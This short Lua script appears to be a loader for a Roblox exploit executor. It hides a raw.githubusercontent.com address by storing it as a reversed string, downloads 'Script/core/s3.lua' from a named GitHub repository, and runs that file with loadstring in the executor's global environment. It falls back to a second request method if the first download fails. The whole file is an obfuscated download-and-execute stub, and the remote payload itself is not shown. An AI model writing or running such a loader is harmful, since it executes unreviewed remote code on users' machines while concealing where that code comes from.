local GITHUB_USER = "henrykyky91-boop"
local GITHUB_REPO = "uiwi"
local BRANCH      = "main"

local _B = "/moc.tnetnocserubutig.war//:sptth"

local function _u(revFile)
	return string.reverse(_B) .. GITHUB_USER .. "/" .. GITHUB_REPO .. "/" .. BRANCH .. string.reverse(revFile) .. "?t=" .. os.time()
end

local url = _u("aul.3s/eroc/tpircS/")

local body
local ok = pcall(function()
	body = game:HttpGet(url, true)
end)

if (not ok or not body or #body < 60) and request then
	pcall(function()
		local r = request({Url = url, Method = "GET"})
		body = r and r.Body
	end)
end

assert(body and body:find("GITHUB_USER", 1, true), "s2: github down")

local fn = assert(loadstring(body, "@bh/s3"))
if setfenv then pcall(setfenv, fn, getgenv()) end
return fn()
